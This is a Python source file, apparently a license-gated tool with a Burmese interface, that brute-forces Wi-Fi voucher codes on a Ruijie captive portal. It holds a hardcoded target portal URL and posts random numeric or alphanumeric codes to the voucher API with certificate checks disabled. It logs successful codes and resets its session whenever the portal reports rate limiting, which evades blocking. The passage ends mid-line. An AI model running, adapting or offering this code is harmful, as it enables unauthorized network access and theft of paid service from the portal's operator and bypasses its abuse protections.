import os, time, json, random, string, sqlite3, re, html, requests, urllib3, hashlib, base64
from urllib.parse import urlparse, parse_qs, urljoin
from rich.console import Console
from rich.layout import Layout
from rich.panel import Panel
from rich.live import Live
from rich.table import Table
from rich.align import Align
from rich.text import Text
from rich.prompt import Prompt, Confirm
from rich.box import ROUNDED, DOUBLE

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
console = Console()

VALID_ENCODED_KEYS = [base64.b64encode(b"aungthinwin").decode()]
LICENSE_FILE = ".anae_license"
DB_KEY_FILE = "auth_keys.db"
LICENSE_DAYS = 60

def init_key_db():
    conn = sqlite3.connect(DB_KEY_FILE, timeout=10)
    c = conn.cursor()
    c.execute('CREATE TABLE IF NOT EXISTS used_keys (key_hash TEXT PRIMARY KEY, activated_at REAL)')
    conn.commit()
    conn.close()

def verify_license():
    init_key_db()
    if os.path.exists(LICENSE_FILE):
        try:
            with open(LICENSE_FILE, "r") as f:
                data = json.load(f)
                if data.get("hash") and data.get("time"):
                    if time.time() - data.get("time") > (LICENSE_DAYS * 24 * 60 * 60):
                        console.print(Panel(Align.center("[bold red]❌ သက်တမ်း ကုန်ဆုံးသွားပါပြီ။ (Key Expired)[/bold red]"), border_style="red"))
                        return False
                    return True
        except Exception:
            pass
    os.system('clear')
    console.print(Panel(Align.center("[bold red]☠️ ဤစနစ်ကို အသုံးပြုရန် Key လိုအပ်ပါသည် ☠️[/bold red]"), border_style="red", box=DOUBLE))
    try:
        user_key = Prompt.ask("[bold yellow]🔑 Key ထည့်ပါ[/bold yellow]").strip()
    except KeyboardInterrupt:
        return False
    if base64.b64encode(user_key.encode()).decode() not in VALID_ENCODED_KEYS:
        console.print("[bold red]❌ Key မမှန်ကန်ပါ။ ပြန်စမ်းပါ။[/bold red]")
        time.sleep(2)
        return False
    key_hash = hashlib.sha256(user_key.encode()).hexdigest()
    conn = sqlite3.connect(DB_KEY_FILE, timeout=10)
    c = conn.cursor()
    c.execute("SELECT 1 FROM used_keys WHERE key_hash=?", (key_hash,))
    if c.fetchone():
        console.print("[bold red]❌ ဤ Key ကို အသုံးပြုပြီးသား ဖြစ်နေပါသည်။[/bold red]")
        conn.close()
        time.sleep(2)
        return False
    c.execute("INSERT INTO used_keys (key_hash, activated_at) VALUES (?, ?)", (key_hash, time.time()))
    conn.commit()
    conn.close()
    with open(LICENSE_FILE, "w") as f:
        json.dump({"hash": key_hash, "time": time.time()}, f)
    console.print(f"[bold green]✅ အတည်ပြုပြီးပါပြီ။ သက်တမ်း {LICENSE_DAYS} ရက်ဖြစ်ပါသည်။[/bold green]")
    time.sleep(1.5)
    return True

SKELETON_LOGO = r"""[bold red]
 ██████╗ ██████╗ ██████╗ ███████╗    ███████╗███████╗ █████╗ ██████╗  ██████╗██╗  ██╗
██╔════╝██╔═══██╗██╔══██╗██╔════╝    ██╔════╝██╔════╝██╔══██╗██╔══██╗██╔════╝██║  ██║
██║     ██║   ██║██║  ██║█████╗      ███████╗█████╗  ███████║██████╔╝██║     ███████║
██║     ██║   ██║██║  ██║██╔══╝      ╚════██║██╔══╝  ██╔══██║██╔══██╗██║     ██╔══██║
╚██████╗╚██████╔╝██████╔╝███████╗    ███████║███████╗██║  ██║██║  ██║╚██████╗██║  ██║
 ╚═════╝ ╚═════╝ ╚═════╝ ╚══════╝    ╚══════╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝
[/bold red]"""

ANAE_LOGO = r"""[bold red]
     █████╗     ████████╗    ██╗    ██╗
    ██╔══██╗    ╚══██╔══╝    ██║    ██║
    ███████║       ██║       ██║ █╗ ██║
    ██╔══██║       ██║       ██║███╗██║
    ██║  ██║       ██║       ╚███╔███╔╝
    ╚═╝  ╚═╝       ╚═╝        ╚══╝╚══╝ 
    [dim]@aungthinwin[/dim]
[/bold red]"""

DB_FILE = "scanner_data.db"
STATE_FILE = "scanner_state.json"
HITS_FILE = "hits.txt"

BASE_SLEEP_MIN = 0.05
BASE_SLEEP_MAX = 0.12
RATE_LIMIT_SLEEP = 1
NETWORK_RETRY_SLEEP = 1.0
SESSION_REFRESH_SLEEP = 2

TARGET_PORTAL_URL = (
    "https://portal-mm-as.ruijienetworks.com/api/auth/wifidog"
    "?stage=portal&gw_id=70856c5f0efc&gw_sn=H1UB2M700579A"
    "&gw_address=192.168.60.1&gw_port=2060&ip=192.168.60.69"
    "&mac=d0:ce:c0:72:b2:62&slot_num=17&nasip=192.168.1.254"
    "&ssid=Voucher&ustate=0&mac_req=1"
    "&url=http%3A%2F%2Fconnectivitycheck%2Egstatic%2Ecom%2Fgenerate%5F204"
    "&chap_id=%5C133"
    "&chap_challenge=%5C170%5C147%5C364%5C245%5C255%5C250%5C054%5C306%5C330%5C145%5C244%5C041%5C373%5C023%5C203%5C140"
    "&timestamp=1796119920"
    "&sign=2a49b2fe05f2b0eaf8a57dc644a95095be4a18f676a652cfb11101735846cac4"
)
DEFAULT_PORTAL_BASE = "https://portal-mm-as.ruijienetworks.com"

session = requests.Session()
session.headers.update({"User-Agent": "Mozilla/5.0 (Linux; Android 10)"})

def clear_screen():
    try: os.system('cls' if os.name == 'nt' else 'clear')
    except Exception: pass

def format_time(seconds):
    try:
        seconds = int(seconds)
        return f"{seconds//3600:02d}:{(seconds%3600)//60:02d}:{seconds%60:02d}"
    except Exception: return "00:00:00"

def normalize_hits(hits):
    if not hits: return []
    return [{"code": h.get("code", ""), "time": h.get("time", "--:--:--")} if isinstance(h, dict) else {"code": h, "time": "--:--:--"} for h in hits]

def hits_codes_only(hits):
    return [h.get("code") if isinstance(h, dict) else h for h in hits]

def init_db():
    try:
        conn = sqlite3.connect(DB_FILE, timeout=10)
        conn.execute('CREATE TABLE IF NOT EXISTS tried_codes (code TEXT PRIMARY KEY)')
        conn.commit()
        return conn
    except Exception: return None

def is_tried(conn, code):
    if conn is None: return False
    try: return conn.execute("SELECT 1 FROM tried_codes WHERE code=?", (code,)).fetchone() is not None
    except Exception: return False

def mark_tried(conn, code):
    if conn is None: return
    try:
        conn.execute("INSERT OR IGNORE INTO tried_codes (code) VALUES (?)", (code,))
        conn.commit()
    except Exception: pass

def load_state():
    try:
        with open(STATE_FILE) as f: return json.load(f)
    except Exception: return None

def save_state(mode, tested, hits):
    try:
        with open(STATE_FILE, "w") as f: json.dump({"mode": mode, "tested": tested, "hits": hits}, f)
    except Exception: pass

def clear_state():
    try: os.remove(STATE_FILE)
    except Exception: pass

def extract_session(value):
    if not value: return None
    try: value = html.unescape(value)
    except Exception: pass
    try:
        q = parse_qs(urlparse(value).query)
        for k, v in q.items():
            if k.lower() in ("sessionid", "session_id", "sid") and v:
                return v[0]
    except Exception: pass
    try:
        m = re.search(r"(?:sessionId|session_id|sid)\s*[:=]\s*['\"]?([a-zA-Z0-9_-]+)", value, re.IGNORECASE)
        return m.group(1) if m else None
    except Exception: return None

def fetch_session():
    try:
        r = session.get(TARGET_PORTAL_URL, timeout=6, allow_redirects=True, verify=False)
        parsed = urlparse(r.url)
        portal_base = f"{parsed.scheme}://{parsed.netloc}" if parsed.scheme and parsed.netloc else DEFAULT_PORTAL_BASE
        candidates = [r.url, r.text] + [h.headers.get("Location", "") for h in r.history] + [h.url for h in r.history]
        for c in candidates:
            sid = extract_session(c)
            if sid: return portal_base, sid
        m = re.search(r"(?:self|window)\.location\.href\s*=\s*['\"]([^'\"]+)['\"]", r.text)
        if m:
            nxt = urljoin(r.url, m.group(1))
            r2 = session.get(nxt, timeout=6, allow_redirects=True, verify=False)
            sid = extract_session(r2.url) or extract_session(r2.text)
            if sid: return portal_base, sid
        return portal_base, "ruijie_session"
    except Exception:
        return DEFAULT_PORTAL_BASE, None

def test_code(portal_base, session_id, code):
    url = f"{portal_base}/api/auth/voucher/?lang=en_US"
    headers = {"Content-Type": "application/json", "Origin": portal_base}
    payload = {"accessCode": code, "sessionId": session_id, "apiVersion": 1, "authCode": "ABCD"}
    try:
        r = session.post(url, json=payload, headers=headers, timeout=6, verify=False)
        return r.text if r.text else "__NETWORK_ERROR__"
    except Exception: return "__NETWORK_ERROR__"

def gen_code(mode, length):
    try:
        if mode == "num": return str(random.randint(0, 10**length - 1)).zfill(length)
        if mode == "eng": return ''.join(random.choices(string.ascii_lowercase, k=length))
        if mode == "mix": return ''.join(random.choices(string.ascii_lowercase + string.digits, k=length))
    except Exception: pass
    return ""

def make_layout(mode_name, current_code, tested, elapsed, status, hits, running_logs):
    layout = Layout()
    layout.split_column(
        Layout(name="top_logo", size=8),
        Layout(name="stats", size=5),
        Layout(name="logs", ratio=2),
        Layout(name="hits", ratio=2),
        Layout(name="bottom_logo", size=8)
    )
    layout["top_logo"].update(Panel(Align.center(Text.from_markup(SKELETON_LOGO)), border_style="red", box=DOUBLE))
    s_disp = Text("Active", style="bold green") if status == "Active" else (Text("Limit", style="bold red") if status == "Limit" else Text("Wait", style="bold yellow"))
    stats_grid = Table.grid(padding=1, expand=True)
    stats_grid.add_column(ratio=1); stats_grid.add_column(ratio=1); stats_grid.add_column(ratio=1); stats_grid.add_column(ratio=1)
    stats_grid.add_row(
        Panel(Align.center(Text(current_code if current_code else "----", style="bold green")), title="🎯 ကုဒ်", border_style="green", box=ROUNDED),
        Panel(Align.center(Text(elapsed, style="bold cyan")), title="⏱ အချိန်", border_style="cyan", box=ROUNDED),
        Panel(Align.center(Text(f"{tested:,}", style="bold yellow")), title="📊 စမ်းသပ်ပြီး", border_style="yellow", box=ROUNDED),
        Panel(Align.center(s_disp), title="⚡ အခြေအနေ", border_style="magenta", box=ROUNDED),
    )
    layout["stats"].update(stats_grid)
    log_table = Table(show_header=False, expand=True, box=None, padding=0)
    log_table.add_column("Logs")
    for lg in running_logs[-7:]: log_table.add_row(lg)
    if not running_logs: log_table.add_row("[dim]စနစ်စတင်နေပါသည်...[/dim]")
    layout["logs"].update(Panel(log_table, title="💻 စနစ်၏ လုပ်ဆောင်ချက်များ", border_style="green", box=ROUNDED))
    hits_table = Table(show_header=True, header_style="bold magenta", expand=True, box=ROUNDED)
    hits_table.add_column("စဉ်", width=5, justify="center")
    hits_table.add_column("ရရှိသော ကုဒ်")
    hits_table.add_column("အချိန်", width=10, justify="center")
    last_hits = hits[-10:]
    for i, h in enumerate(last_hits, 1):
        c = h.get("code", "") if isinstance(h, dict) else h
        t = h.get("time", "--:--:--") if isinstance(h, dict) else "--:--:--"
        hits_table.add_row(str(i), f"[bold green]{c}[/bold green]", f"[dim cyan]{t}[/dim cyan]")
    if not last_hits: hits_table.add_row("", "[dim]ကုဒ် မရသေးပါ...[/dim]", "")
    layout["hits"].update(Panel(hits_table, title=f"🎁 ရရှိထားသော ကုဒ်များ ({len(hits)})", border_style="red", box=ROUNDED))
    layout["bottom_logo"].update(Panel(Align.center(Text.from_markup(ANAE_LOGO)), border_style="red", box=DOUBLE))
    return layout

def scan_loop(mode, length, start_tested=0, start_hits=None):
    mode_str, mode_name = f"{mode}_{length}", f"{mode.upper()} {length}"
    hits = normalize_hits(start_hits) if start_hits else []
    running_logs, tested, start_time = [], start_tested, time.time()
    portal_base, session_id, net_error_streak = None, None, 0
    conn = init_db()
    live = live_cm = None
    try:
        initial = make_layout(mode_name, "----", tested, "00:00:00", "--", hits, running_logs)
        live_cm = Live(initial, refresh_per_second=6, screen=True)
        live = live_cm.__enter__()
    except Exception:
        live = live_cm = None

    def _update(code, status):
        if live is None: return
        try: live.update(make_layout(mode_name, code, tested, format_time(time.time() - start_time), status, hits, running_logs))
        except Exception: pass

    def push_log(msg):
        running_logs.append(f"[dim]{time.strftime('%H:%M:%S')}[/dim] {msg}")

    try:
        push_log("စနစ်ကို စတင်နေပါသည်...")
        while True:
            try:
                if not session_id or not portal_base:
                    _update("----", "--")
                    portal_base, session_id = fetch_session()
                    if not session_id:
                        time.sleep(SESSION_REFRESH_SLEEP)
                        portal_base, session_id = DEFAULT_PORTAL_BASE, "ruijie_session"
                    net_error_streak = 0
                code = gen_code(mode, length)
                if not code: time.sleep(BASE_SLEEP_MIN); continue
                if is_tried(conn, code): continue
                mark_tried(conn, code)
                tested += 1
                save_state(mode_str, tested, hits)
                push_log(f"စမ်းသပ်နေသည် : [bold yellow]{code}[/bold yellow]")
                _update(code, "Active")
                res = test_code(portal_base, session_id, code)
                low = (res or "").lower()
                if res == "__NETWORK_ERROR__" or res == "":
                    net_error_streak += 1
                    time.sleep(NETWORK_RETRY_SLEEP)
                    if net_error_streak >= 10:
                        session_id, net_error_streak = None, 0
                    continue
                net_error_streak = 0
                if any(k in low for k in ("request limited", "blocked", "too many", '"limit"')):
                    _update(code, "Limit")
                    push_log(f"[red]စနစ် ပိတ်ဆို့ခံရသည်! {RATE_LIMIT_SLEEP} စက္ကန့် စောင့်ပါ...[/red]")
                    time.sleep(RATE_LIMIT_SLEEP)
                    session_id = None
                    continue
                if any(k in low for k in ("session timed out", "session timeout
